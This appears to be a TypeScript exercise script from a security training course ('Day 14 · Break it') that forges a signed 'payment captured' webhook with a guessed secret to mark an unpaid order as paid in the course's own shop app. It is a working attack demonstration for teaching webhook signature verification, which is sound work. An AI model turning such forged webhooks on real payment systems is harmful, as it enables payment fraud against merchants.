// Day 14 · Break it: anyone on the internet can call your webhook URL. Send a "payment captured" for an
// unpaid order, signed with a made-up secret.
// Usage: npm run attack:day14-forged-webhook
import { start } from "./lib";
import { loginAs } from "../checks/lib/http";
import { pendingOrder } from "../checks/lib/shop";
import { orderStatus, sendWebhook, signedWebhook } from "../checks/lib/payments";

async function main() {
  start("Day 14 · Forged webhook");
  const order = await pendingOrder(await loginAs("checker"), 3);
  console.log(`Order #${order.id} is ${(await orderStatus(order.id)).status}. Nobody has paid.`);
  const { body, signature } = signedWebhook("pay_forged000001", order.razorpayOrderId, 100, "i-guessed-this");
  const res = await sendWebhook(body, signature, `evt_forged_${Date.now()}`);
  console.log(`Forged webhook → ${res.status}`);
  await new Promise((resolve) => setTimeout(resolve, 2000));
  console.log(`Order #${order.id} is now: ${(await orderStatus(order.id)).status}`);
  process.exit(0);
}

main();
